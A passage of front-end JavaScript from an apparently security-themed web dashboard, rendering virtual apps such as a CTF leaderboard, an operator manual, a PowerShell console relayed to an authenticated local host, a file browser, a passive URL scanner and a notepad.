          SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'AndroidOS Window Transitions' }), transSel]),
          SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Comfort UI Scale' }), scaleRange, scaleLbl]),
          SEC.el('div', { className: 'cmd-setting-row' }, [
            SEC.el('span', { text: 'CyberConky v3.5.2 Telemetry HUD' }),
            SEC.el('button', {
              type: 'button',
              className: `cmd-mini-btn${vDispCfg.showConky ? ' cmd-mini-btn--ok is-active' : ''}`,
              text: vDispCfg.showConky ? 'VISIBLE' : 'HIDDEN',
              onClick: () => { vDispCfg.showConky = !vDispCfg.showConky; saveVDispCfg(); applyVDisplayConfigToDom(); populateVirtualWindowBody('vcontrol', bodyEl, winObjRef); }
            })
          ]),
          SEC.el('div', { className: 'cmd-setting-row' }, [
            SEC.el('span', { text: 'Night Comfort Filter' }),
            SEC.el('button', {
              type: 'button',
              className: `cmd-mini-btn${vDispCfg.nightLight ? ' cmd-mini-btn--ok is-active' : ''}`,
              text: vDispCfg.nightLight ? 'ON' : 'OFF',
              onClick: () => { vDispCfg.nightLight = !vDispCfg.nightLight; saveVDispCfg(); applyVDisplayConfigToDom(); populateVirtualWindowBody('vcontrol', bodyEl, winObjRef); }
            })
          ])
        ]));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'DISPLAY RES SETTINGS', onClick: () => launchVirtualApp('vdisplay-cfg') }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'BG STUDIO (.MP4/.PNG)', onClick: () => { vBgStudioOpen = true; vBgStudioEl.classList.remove('is-hidden'); } }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'FULL MONITOR MODE', onClick: () => setVDisplayFullscreen(!vDisplayFull) })
        ]));
        return;
      }

      if (appId === 'vwof') {
        let vWofFilter = 'all';
        let vWofSort = 'score-desc';
        let vWofQuery = '';
        let vWofData = { wallOfFame: [], entries: [] };

        const statusBadge = SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Syncing verified cybersecurity challengers...' });
        const listMount = SEC.el('div', { className: 'cmd-vwof-list' });
        const searchIn = SEC.el('input', {
          type: 'search',
          className: 'cmd-vwof-search',
          placeholder: 'Search name, role, skill, quest...'
        });
        const sortSel = SEC.el('select', {
          className: 'cmd-ctf-select',
          'aria-label': 'Sort Wall of Fame by score',
          onChange: (e) => { vWofSort = e.target.value; renderCards(); playDeckSfx('tty-key'); }
        }, [
          SEC.el('option', { value: 'score-desc', text: 'Score: High → Low' }),
          SEC.el('option', { value: 'solved-desc', text: 'Most Solved' }),
          SEC.el('option', { value: 'rank-desc', text: 'Rank: High → Low' }),
          SEC.el('option', { value: 'score-asc', text: 'Score: Low → High' })
        ]);

        const catKeys = ['all', 'gm', 'elite', 'rising'];
        const tabBtns = [
          ['all', '🌟 ALL TIERS'],
          ['gm', '🏆 GRANDMASTERS'],
          ['elite', '🔥 ELITE (R4-8)'],
          ['rising', '⚡ RISING (R0-3)']
        ].map(([key, label]) => SEC.el('button', {
          type: 'button',
          className: `cmd-mini-btn${key === 'all' ? ' cmd-mini-btn--ok' : ''}`,
          text: label,
          onClick: () => {
            vWofFilter = key;
            tabBtns.forEach((b, i) => b.classList.toggle('cmd-mini-btn--ok', catKeys[i] === key));
            renderCards();
            playDeckSfx('tty-key');
          }
        }));

        const getTierCat = (e) => {
          const totalQ = Number(e.totalQuests || CTF_QUEST_CHAIN.length || 200);
          if (e.pinnedFounder || e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= totalQ || Number(e.rank || 0) >= 9) return 'gm';
          if (Number(e.rank || 0) >= 4) return 'elite';
          return 'rising';
        };
        const sortProfiles = (arr) => arr.slice().sort((a, b) => {
          const fpDiff = Number(b.founderPriority || 0) - Number(a.founderPriority || 0);
          if (fpDiff !== 0) return fpDiff;
          const xa = Number(a.xp || 0); const xb = Number(b.xp || 0);
          const sa = Number(a.solvedCount || 0); const sb = Number(b.solvedCount || 0);
          const ra = Number(a.rank || 0); const rb = Number(b.rank || 0);
          if (vWofSort === 'score-asc') return (xa - xb) || (sa - sb) || (ra - rb);
          if (vWofSort === 'solved-desc') return (sb - sa) || (xb - xa) || (rb - ra);
          if (vWofSort === 'rank-desc') return (rb - ra) || (xb - xa) || (sb - sa);
          return (xb - xa) || (sb - sa) || (rb - ra);
        });
        const fmtBioUtc = (iso) => {
          if (!iso) return '';
          const d = new Date(iso);
          if (Number.isNaN(d.getTime())) return '';
          return `${d.getUTCFullYear()}-${String(d.getUTCMonth() + 1).padStart(2, '0')}-${String(d.getUTCDate()).padStart(2, '0')} ${String(d.getUTCHours()).padStart(2, '0')}:${String(d.getUTCMinutes()).padStart(2, '0')} UTC`;
        };

        const renderCards = () => {
          listMount.textContent = '';
          const allArr = sortProfiles(Array.isArray(vWofData.entries) ? vWofData.entries : []);
          const q = String(vWofQuery || '').trim().toLowerCase();
          const list = allArr.filter((e) => {
            if (vWofFilter !== 'all' && getTierCat(e) !== vWofFilter) return false;
            if (!q) return true;
            const hay = [
              e.callsign, e.roleTitle || '', e.bio || '', e.location || '', e.rankTitle || '', e.timeSpentLabel || '',
              ...(e.skills || []), ...((e.solvedQuests || []).map((s) => `${s.id} ${s.title}`))
            ].join(' ').toLowerCase();
            return hay.includes(q);
          });

          if (!list.length) {
            listMount.appendChild(SEC.el('div', { className: 'cmd-vwof-bio-card is-gm' }, [
              SEC.el('div', { className: 'cmd-vwof-bio-name', text: vWofFilter === 'gm' ? '👑 Apex Founders & Verified CISO Grandmasters' : 'No Challenger Biographies Match Filter' }),
              SEC.el('div', {
                className: 'cmd-vwof-bio-summary',
                text: vWofFilter === 'gm'
                  ? `Complete all ${CTF_QUEST_CHAIN.length} Big Arena missions (${CTF_TOTAL_XP_POOL.toLocaleString()} XP • Rank 9) inside TerminalDeck, then submit your official Name, Role, Biography & Skills Obtained in "MY PROFILE & FINISHED" — real IPs are NEVER leaked!`
                  : 'Try clearing your search filter or start solving missions inside TerminalDeck ("hop 1") to appear live on the Wall of Fame Bulletin.'
              })
            ]));
            return;
          }

          const groups = [
            { key: 'gm', title: `👑 TIER 1 // APEX FOUNDERS & CISO GRANDMASTERS (${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} • RANK 9)`, sepCls: 'cmd-ctf-tier-sep cmd-ctf-tier-sep--gm' },
            { key: 'elite', title: '🔥 TIER 2 // ELITE & HARD SPECIALISTS (RANK 4–8)', sepCls: 'cmd-ctf-tier-sep cmd-ctf-tier-sep--elite' },
            { key: 'rising', title: '⚡ TIER 3 // RISING & LOW-RANK CHALLENGERS (RANK 0–3)', sepCls: 'cmd-ctf-tier-sep' }
          ];
          const dirTag = vWofSort === 'score-asc' ? 'LOW → HIGH SCORE' : 'HIGH → LOW SCORE';
          let rankIdx = 0;

          groups.forEach((grp) => {
            const bucket = list.filter((e) => getTierCat(e) === grp.key);
            if (!bucket.length) return;
            listMount.appendChild(SEC.el('div', { className: grp.sepCls }, [
              SEC.el('span', { text: grp.title }),
              SEC.el('span', { text: `${bucket.length} PROFILE(S) • ${dirTag}` })
            ]));
            bucket.forEach((e) => {
              rankIdx += 1;
              const isFounder = Boolean(e.pinnedFounder);
              const isGm = grp.key === 'gm';
              const totalQ = Number(e.totalQuests || CTF_QUEST_CHAIN.length || 200);
              const solvedArr = Array.isArray(e.solvedQuests) ? e.solvedQuests : [];
              const skillsArr = Array.isArray(e.skills) ? e.skills : [];
              const topIds = solvedArr.slice(0, 6).map((s) => s.id).join(', ');
              const regionLabel = e.location && !/^\d+\.\d+/.test(e.location) ? e.location : 'Global Defender Node';
              const bioSummary = Number(e.solvedCount || 0) > 0
                ? `Verified Defender Record: ${Number(e.xp || 0).toLocaleString()} XP earned • ${e.solvedCount}/${totalQ} missions completed${topIds ? ` (${topIds}${Number(e.solvedCount || 0) > 6 ? ` +${Math.max(0, Number(e.solvedCount || 0) - 6)} more` : ''})` : ''}.`
                : `Entered the ${totalQ}-Quest Real-Time Training Arena at ${e.rankTitle} and actively building defensive cybersecurity skills.`;
              const sTxt = fmtBioUtc(e.startedAt);
              const fTxt = fmtBioUtc(e.completedAt);
              const timeLine = [`⏱ Time Spent: ${e.timeSpentLabel || 'Active Session'}`, sTxt ? `Started: ${sTxt}` : '', fTxt ? `Completed: ${fTxt}` : ''].filter(Boolean).join(' • ');

              const missionsDrawer = SEC.el('div', { className: 'cmd-vwof-bio-missions is-hidden' });
              if (solvedArr.length) {
                solvedArr.slice(0, 30).forEach((sq) => {
                  missionsDrawer.appendChild(SEC.el('div', {}, [
                    SEC.el('strong', { text: `✓ ${sq.id} [${String(sq.tier || 'easy').toUpperCase()}] — ${sq.title || sq.id} (+${sq.xp || 100} XP)` }),
                    SEC.el('div', { text: `🎓 Skill: ${sq.domain || 'Cyber Defense'}${sq.lesson ? ` • ${sq.lesson}` : ''}` })
                  ]));
                });
              } else {
                missionsDrawer.appendChild(SEC.el('div', { text: 'No finished missions recorded yet.' }));
              }

              const toggleBtn = SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn',
                text: `📖 BIO & MISSIONS (${Number(e.solvedCount || solvedArr.length)}) ▾`,
                onClick: () => {
                  const hid = missionsDrawer.classList.toggle('is-hidden');
                  toggleBtn.textContent = hid ? `📖 BIO & MISSIONS (${Number(e.solvedCount || solvedArr.length)}) ▾` : 'HIDE MISSIONS ▴';
                }
              });

              const founderTag = isFounder ? (Number(e.founderPriority) >= 2 ? ' [APEX FOUNDER]' : ' [OFFICIAL COLLECTIVE]') : (e.featured ? ' ★' : '');
              listMount.appendChild(SEC.el('article', { className: `cmd-vwof-bio-card${isGm ? ' is-gm' : ''}${isFounder ? ' cmd-ctf-wof-card--founder' : ''}` }, [
                SEC.el('div', { className: 'cmd-vwof-bio-head' }, [
                  SEC.el('div', {}, [
                    SEC.el('div', { className: 'cmd-vwof-bio-name', text: `${isFounder ? '👑 ' : (isGm ? '🏆 ' : '')}#${rankIdx} ${e.callsign}${founderTag}` }),
                    SEC.el('div', { className: 'cmd-vwof-bio-role', text: e.roleTitle || (isGm ? `Verified CISO Grandmaster (${totalQ}/${totalQ})` : e.rankTitle) }),
                    SEC.el('div', { className: 'cmd-vwof-bio-priv', text: `🔒 IP PRIVACY PROTECTED • ${regionLabel}` })
                  ]),
                  SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `${Number(e.xp || 0).toLocaleString()} XP` })
                ]),
                SEC.el('div', { className: 'cmd-ctf-time-row', text: timeLine }),
                ...(e.bio ? [SEC.el('div', { className: 'cmd-vwof-bio-quote', text: `"${e.bio}"` })] : []),
                SEC.el('div', { className: 'cmd-vwof-bio-summary', text: bioSummary }),
                ...(skillsArr.length
                  ? [SEC.el('div', { className: 'cmd-ctf-skill-row' }, skillsArr.slice(0, 6).map((sk) => SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `✓ ${sk}` })))]
                  : []),
                SEC.el('div', { className: 'cmd-action-row' }, [
                  toggleBtn,
                  ...(e.socialUrl && /^https:\/\//i.test(e.socialUrl)
                    ? [SEC.el('a', { className: 'cmd-ctf-wof-link', href: e.socialUrl, target: '_blank', rel: 'noopener noreferrer', text: '↗ Verified Link' })]
                    : [])
                ]),
                missionsDrawer
              ]));
            });
          });
        };

        const loadLiveWall = async () => {
          statusBadge.textContent = 'Syncing live Wall of Fame biographies...';
          const apiBase = resolveCtfLeaderboardOrigin();
          let data = null;
          if (apiBase.ok) {
            data = await fetch(`${apiBase.base}/api/public/ctf-leaderboard`, { cache: 'no-store' })
              .then((r) => (r.ok ? r.json() : null))
              .catch(() => null);
          }
          if (!data || !data.ok) {
            data = await fetch('assets/data/wall-of-fame.json', { cache: 'no-store' })
              .then((r) => (r.ok ? r.json() : null))
              .catch(() => null);
          }
          const entries = Array.isArray(data && data.entries) ? data.entries : [];
          const wof = Array.isArray(data && data.wallOfFame) && data.wallOfFame.length
            ? data.wallOfFame
            : entries.filter((e) => e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= CTF_QUEST_CHAIN.length || Number(e.rank || 0) >= 9);
          vWofData = { wallOfFame: wof, entries };
          statusBadge.textContent = `🏆 ${wof.length} Grandmasters • ${entries.length} Live Defenders • Sorted High → Low • 🔒 Zero Real IP Leak`;
          renderCards();
        };

        searchIn.addEventListener('input', () => { vWofQuery = searchIn.value; renderCards(); });

        const wrap = SEC.el('div', { className: 'cmd-vwof-wrap' }, [
          SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '🏆 WALL OF FAME // CATEGORIZED HIGH → LOW RANKING & CHALLENGER BIOGRAPHIES' }),
          SEC.el('div', { className: 'cmd-vwof-bar' }, [
            SEC.el('div', { className: 'cmd-vwof-tabs' }, [
              ...tabBtns,
              sortSel,
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻', title: 'Refresh Live Wall of Fame', onClick: () => loadLiveWall() }),
              SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn cmd-mini-btn--amber',
                text: '👤 SUBMIT BIO',
                onClick: () => { toggleVirtualDisplay(false); openCtfProfileModal(); }
              })
            ]),
            searchIn
          ]),
          statusBadge,
          listMount
        ]);
        bodyEl.appendChild(wrap);
        loadLiveWall();
        return;
      }

      if (appId === 'vmanual') {
        const MANUAL_TOPICS = {
          overview: 'CYBERDECK OS PROFESSIONAL v3.1.0 NEON APEX CINEMA & V-DISPLAY v12.0.0\n------------------------------------------------------------------------\n• Built for White-Hat Defenders, Forensic Investigators & Citizens.\n• 32 Native CyberDeckOS Linux Apps + 21 Integrated Web V-DISPLAY Tools.\n• Zero-Click Boot Auto-Sync Daemon, Hollywood Multi-Terminal Plymouth + KDE Splash.\n• 21 Watermarked 4K Wallpapers + AndroidOS-Style Window Transitions.',
          anon: 'ANONYMITY, TOR, PROXYCHAINS & WIREGUARD BEST PRACTICES\n------------------------------------------------------------------------\n1. Never stack Tor (127.0.0.1:9050) on top of Tor inside Residential Relay.\n   CyberDeckOS v3.1 & CyberBrowser v3.1 automatically strip loopback self-loops!\n2. Use 13 Anonymous Mode for fail-closed Tor + IPv6 Drop + DNS Lock.\n3. Use 23 VPN Hub for WireGuard .conf imports (0750 /etc/wireguard) & CloudWARP.\n4. Use 28 ProxyChains-NG Studio for CLI multi-hop chaining (proxychains4 -q <cmd>).',
          audit: 'CYBERAUDIT STUDIO & CYBERSHIELD ANTI-DDOS (AUTHORIZED ONLY)\n------------------------------------------------------------------------\n• 32 CyberAudit Studio combines Passive Headers/TLS/DNS inspection with\n  Nmap, Nikto, WhatWeb, Gobuster, OWASP ZAP & Burp Suite for authorized assets.\n• 30 CyberShield Anti-DDoS provides 4 real defensive layers (zero botnets!):\n  Kernel SYN-Cookies + nftables Feodo Blocklist + L7 Scrubbing Proxy + Edge API.',
          trace: 'CYBERTRACE OSINT & CYBERUNMASK ATTRIBUTION\n------------------------------------------------------------------------\n• Query live GeoIP, ASN, ISP, Reverse PTR & Proxy/CDN heuristics.\n• "No Reverse PTR Record" means the IP owner published no rDNS hostname.\n• Click "OPEN IN WORLD 3D" to inspect targets inside GOD\'S EYE 3D Earth.'
        };
        const manPre = SEC.el('pre', { className: 'cmd-vapp-pre', text: MANUAL_TOPICS.overview });
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '31 OPERATOR FIELD MANUAL // CYBERDECK OS v3.1 & V-DISPLAY v12.0' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-vapp-tabs' }, [
          ['OVERVIEW', 'overview'],
          ['ANON & VPN', 'anon'],
          ['AUDIT & ANTI-DDOS', 'audit'],
          ['OSINT TRACE', 'trace']
        ].map(([lbl, key]) => SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: lbl,
          onClick: () => { manPre.textContent = MANUAL_TOPICS[key]; playDeckSfx('tty-key'); }
        }))));
        bodyEl.appendChild(manPre);
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↗ OPEN FULL ONLINE OPERATOR GUIDE', onClick: () => global.open('cyberdeckos-guide.html', '_blank', 'noopener,noreferrer') })
        ]));
        return;
      }

      if (appId === 'vpwsh') {
        const V_WHD_PS = {
          hasCustomProfile: true,
          shellLabel: 'PowerShell 7.4 // CyberDeckOS',
          loadMs: 36,
          cwd: '~',
          customBannerRaw: [
            '██╗    ██╗██╗  ██╗██╗████████╗███████╗██╗  ██╗ █████╗ ████████╗██████╗ ███████╗██╗   ██╗',
            '██║    ██║██║  ██║██║╚══██╔══╝██╔════╝██║  ██║██╔══██╗╚══██╔══╝██╔══██╗██╔════╝██║   ██║',
            '██║ █╗ ██║███████║██║   ██║   █████╗  ███████║███████║   ██║   ██║  ██║█████╗  ██║   ██║',
            '██║███╗██║██╔══██║██║   ██║   ██╔══╝  ██╔══██║██╔══██║   ██║   ██║  ██║██╔══╝  ╚██╗ ██╔╝',
            '╚███╔███╔╝██║  ██║██║   ██║   ███████╗██║  ██║██║  ██║   ██║   ██████╔╝███████╗ ╚████╔╝ ',
            ' ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═════╝ ╚══════╝  ╚═══╝  ',
            'x.com/TeamWhiteHatDev',
            '[ USER   ] whitehat',
            '[ SYSTEM ] CYBERDECKOS',
            '[ SHELL  ] PowerShell 7.4 // CyberDeckOS',
            '[ STATUS ] Online'
          ].join('\n'),
          customPromptRaw: '┌──F*ckTh3Syst3m(whitehat@CYBERDECKOS)-[~]\n└─$'
        };
        const ps = (hostAuthState.pwshState && hostAuthState.pwshState.hasCustomProfile) ? hostAuthState.pwshState : V_WHD_PS;
        const hasCustom = true;
        const activeCwd = hostAuthState.cwd || ps.cwd || '~';
        const outPre = SEC.el('div', { className: 'cmd-pwsh-screen' });
        const renderLog = () => {
          const curPs = (hostAuthState.pwshState && hostAuthState.pwshState.hasCustomProfile) ? hostAuthState.pwshState : V_WHD_PS;
          const curCwd = hostAuthState.cwd || curPs.cwd || activeCwd;
          outPre.textContent = '';
          outPre.appendChild(renderSharedCustomBanner(curPs));
          shellExecLog.slice(-12).forEach((ent) => {
            const entCwd = ent.cwd || curCwd;
            const pr = formatSharedCustomPrompt(curPs, entCwd);
            pr.topLines.forEach((tl) => outPre.appendChild(renderSharedPromptTop(tl)));
            outPre.appendChild(SEC.el('div', { className: 'cmd-pwsh-cmdline' }, [
              ...renderSharedPromptPrefix(pr.inputPrefix),
              SEC.el('span', { text: ` ${ent.command}` })
            ]));
            if (ent.stdout) outPre.appendChild(SEC.el('pre', { className: 'cmd-pwsh-stdout', text: ent.stdout }));
            if (ent.stderr) outPre.appendChild(SEC.el('pre', { className: 'cmd-pwsh-stderr', text: ent.stderr }));
          });
          outPre.scrollTop = outPre.scrollHeight;
        };
        renderLog();
        const vIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-pwsh-input',
          placeholder: 'Run PowerShell cmdlet inside Virtual Screen (e.g. Get-Date, Get-Help, ls, ipconfig)...',
          autocomplete: 'off'
        });
        vIn.addEventListener('focus', () => { lastFocusedInput = vIn; });
        const activePr = hasCustom ? formatSharedCustomPrompt(ps, activeCwd) : null;
        const formEl = SEC.el('form', {
          className: 'cmd-pwsh-inputwrap',
          onSubmit: async (e) => {
            e.preventDefault();
            const val = vIn.value.trim();
            if (!val) return;
            vIn.value = '';
            if (hostAuthState.authenticated) {
              await runHostShellCommand('powershell', val);
              renderLog();
            } else {
              shellExecLog.push({ ts: new Date().toISOString().slice(11, 19), shell: 'powershell', cwd: 'V-SCREEN', command: val, exitCode: 0, durationMs: 1, stdout: '[SANDBOX] Authenticate via AUTH HOST on localhost to execute real Windows PowerShell commands.', stderr: '' });
              renderLog();
            }
          }
        }, [
          ...(hasCustom && activePr ? activePr.topLines.map((tl) => renderSharedPromptTop(tl)) : []),
          SEC.el('div', { className: 'cmd-pwsh-inputbar' }, [
            SEC.el('span', { className: 'cmd-pwsh-prompt' }, hasCustom && activePr
              ? renderSharedPromptPrefix(activePr.inputPrefix)
              : [document.createTextNode(`PS ${activeCwd}>`)]
            ),
            vIn,
            SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'RUN ↵' })
          ])
        ]);
        bodyEl.appendChild(SEC.el('div', { className: `cmd-pwsh-console${hasCustom ? ' is-custom-profile' : ' is-stock-pwsh'}` }, [
          SEC.el('div', { className: 'cmd-pwsh-titlebar' }, [
            SEC.el('span', { text: `${ps?.shellLabel || 'PowerShell'} // DEV CLI (PYTHON • PIP • NPM • GIT)` }),
            SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↻ UPDATE GIT/NPM', onClick: async () => { await runDeckRepoUpdate('all', 'all'); renderLog(); } }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'PYTHON', onClick: async () => { await runHostShellCommand('powershell', 'python --version; pip --version'); renderLog(); } }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'NPM', onClick: async () => { await runHostShellCommand('powershell', 'node -v; npm -v'); renderLog(); } }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'GIT', onClick: async () => { await runHostShellCommand('powershell', 'git --version; git status -sb'); renderLog(); } }),
              SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn',
                text: '↻ SYNC',
                onClick: async () => {
                  if (hostAuthState.authenticated) await fetchHostPwshState();
                  populateVirtualWindowBody('vpwsh', bodyEl, winObjRef);
                }
              })
            ])
          ]),
          outPre,
          formEl
        ]));
        if (hostAuthState.authenticated && (!ps || !ps.customPromptRaw)) {
          fetchHostPwshState().then(() => {
            if (bodyEl.isConnected) populateVirtualWindowBody('vpwsh', bodyEl, winObjRef);
          });
        }
        return;
      }

      if (appId === 'vfiles') {
        const fsInfo = hostAuthState.fsData;
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            ...(fsInfo && fsInfo.parent ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬆ UP', onClick: async () => { await fetchHostDirectory(fsInfo.parent); populateVirtualWindowBody('vfiles', bodyEl); } })] : []),
            SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn',
              text: '↻ REFRESH',
              onClick: async () => {
                if (hostAuthState.authenticated) await fetchHostDirectory(hostAuthState.cwd || '');
                populateVirtualWindowBody('vfiles', bodyEl);
              }
            }),
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: fsInfo ? fsInfo.dir : '/virtual/fs-os' })
          ])
        );
        const listEl = SEC.el('div', { className: 'cmd-fs-list' });
        if (fsInfo && Array.isArray(fsInfo.entries)) {
          fsInfo.entries.slice(0, 60).forEach((ent) => {
            listEl.appendChild(
              SEC.el('button', {
                type: 'button',
                className: `cmd-fs-row${ent.isDir ? ' is-dir' : ''}`,
                onClick: async () => {
                  if (ent.isDir) {
                    await fetchHostDirectory(ent.fullPath);
                    populateVirtualWindowBody('vfiles', bodyEl);
                  } else {
                    launchVirtualApp('vpwsh');
                    runHostShellCommand('powershell', `Get-Item -LiteralPath "${ent.fullPath.replace(/"/g, '')}" | Format-List`);
                  }
                }
              }, [
                SEC.el('span', { className: 'cmd-fs-name', text: `${ent.isDir ? '📁 ' : '📄 '}${ent.name}` }),
                SEC.el('span', { className: 'cmd-fs-meta', text: ent.isDir ? '<DIR>' : `${ent.size} B` })
              ])
            );
          });
        } else {
          Object.keys(VIRTUAL_FILES).forEach((fname) => {
            listEl.appendChild(
              SEC.el('button', {
                type: 'button',
                className: 'cmd-fs-row',
                onClick: () => {
                  const padWin = launchVirtualApp('vpad');
                  const ta = padWin?.el?.querySelector('textarea');
                  if (ta) ta.value = VIRTUAL_FILES[fname].join('\n');
                }
              }, [
                SEC.el('span', { className: 'cmd-fs-name', text: `📄 ${fname}` }),
                SEC.el('span', { className: 'cmd-fs-meta', text: 'VIRTUAL' })
              ])
            );
          });
        }
        bodyEl.appendChild(listEl);
        return;
      }

      if (appId === 'vapps') {
        const list = [
          ...(hostAuthState.programsData?.builtins || [
            { key: 'chrome', name: 'Google Chrome', category: 'Browsers' },
            { key: 'powershell', name: 'PowerShell 7', category: 'Terminals' },
            { key: 'cmd', name: 'Command Prompt', category: 'Terminals' },
            { key: 'explorer', name: 'File Explorer', category: 'System' },
            { key: 'code', name: 'VS Code', category: 'Dev' },
            { key: 'notepad', name: 'Notepad', category: 'Utilities' },
            { key: 'calc', name: 'Calculator', category: 'Utilities' },
            { key: 'taskmgr', name: 'Task Manager', category: 'System' }
          ]),
          ...(hostAuthState.programsData?.installed || []).slice(0, 32)
        ];
        const grid = SEC.el('div', { className: 'cmd-programs-grid' }, list.map((p) =>
          SEC.el('div', { className: 'cmd-prog-card' }, [
            SEC.el('span', { className: 'cmd-prog-card__cat', text: p.category }),
            SEC.el('span', { className: 'cmd-prog-card__name', text: p.name }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '▶ RUN', onClick: () => launchHostApp(p.key) })
          ])
        ));
        bodyEl.appendChild(grid);
        return;
      }

      if (appId === 'vweb') {
        const urlIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-search-input',
          placeholder: 'Enter domain or URL to inspect (e.g. github.com)...',
          value: lastScanResult?.targetUrl || lastScanResult?.hostname || 'https://futuristicsoftwares.github.io'
        });
        const resBox = SEC.el('div', { className: 'cmd-deck-card' });
        const renderScanOut = (d) => {
          resBox.textContent = '';
          if (!d) {
            resBox.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Enter any URL and click SCAN to run real passive DNS/TLS/Header intelligence inside the Virtual Display.' }));
            return;
          }
          if (d.loading) {
            resBox.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: `Scanning ${d.target}...` }));
            return;
          }
          if (d.error) {
            resBox.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: d.error }));
            return;
          }
          const sHost = d.hostname || d.host || d.targetUrl || 'Unknown';
          const sIp = d.network?.primaryIp || d.ip || 'Unresolved';
          const sStatus = d.httpStatus ?? d.statusCode ?? 'N/A';
          const sSrv = d.headers?.server || d.fingerprint?.webServer || d.server || 'Undisclosed';
          const sIsp = d.network?.isp || d.isp || 'Unknown ISP';
          const sGeo = d.network?.realLocationLabel || [d.network?.city, d.network?.country].filter(Boolean).join(', ') || d.location || 'Unknown';
          resBox.appendChild(kv('HOST / IP', `${sHost} (${sIp})`));
          resBox.appendChild(kv('GRADE / SCORE', `${d.grade || 'N/A'} (${d.score ?? 'N/A'}/100 • ${d.latencyMs ? `${d.latencyMs}ms` : 'LIVE'})`));
          resBox.appendChild(kv('SERVER / HTTP', `HTTP ${sStatus} • ${sSrv}`));
          resBox.appendChild(kv('ISP / GEO', `${sIsp} • ${sGeo}`));
          resBox.appendChild(kv('TLS ISSUER', d.tls?.issuerOrg || d.tls?.subjectCN || 'N/A'));
          if (Array.isArray(d.weaknesses) && d.weaknesses.length) {
            resBox.appendChild(kv('FINDINGS', `${d.weaknesses.length} Security Recommendations Detected`));
          }
        };
        renderScanOut(lastScanResult);
        const doScan = async () => {
          const target = urlIn.value.trim();
          if (!target) return;
          renderScanOut({ loading: true, target });
          try {
            const r = await fetch('/api/public/osint-scan', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ url: target })
            });
            const data = await r.json();
            lastScanResult = r.ok ? data : { error: data.error || `HTTP ${r.status}`, target };
            renderScanOut(lastScanResult);
          } catch (_e) {
            renderScanOut({ error: 'Local server required for passive URL scan.', target });
          }
        };
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            urlIn,
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '🔍 SCAN', onClick: doScan }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '🌐 OPEN TAB', onClick: () => { const u = urlIn.value.trim(); if (/^https?:\/\//i.test(u)) global.open(u, '_blank', 'noopener,noreferrer'); } })
          ])
        );
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            ['01 Home', 'index.html'], ['02 Gallery', 'gallery.html'], ['03 Store', 'store.html'], ['04 Security', 'security.html'], ['05 About', 'about.html']
          ].map(([lbl, href]) => SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: lbl, onClick: () => { global.location.href = href; } })))
        );
        bodyEl.appendChild(resBox);
        return;
      }

      if (appId === 'vpad') {
        const PAD_KEY = 'fs_cyberpad_notes_v10';
        let savedText = '';
        try { savedText = (global.localStorage && global.localStorage.getItem(PAD_KEY)) || ''; } catch (_e) { /* ignore */ }
        const area = SEC.el('textarea', {
          className: 'cmd-vpad-area',
          placeholder: 'FS-OS CyberPad // Type scripts, incident notes, IOCs, or developer memos (auto-saved locally)...'
        });
        area.value = savedText || '// FS-OS CYBERPAD // VIRTUAL SCREEN SCRATCHPAD\n// Operator: Team White Hat\n';
        area.addEventListener('input', () => {
          try { if (global.localStorage) global.localStorage.setItem(PAD_KEY, area.value); } catch (_e) { /* ignore */ }
        });
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '📋 COPY', onClick: () => { if (navigator.clipboard) navigator.clipboard.writeText(area.value).catch(() => {}); showToast('CyberPad copied to clipboard'); } }),
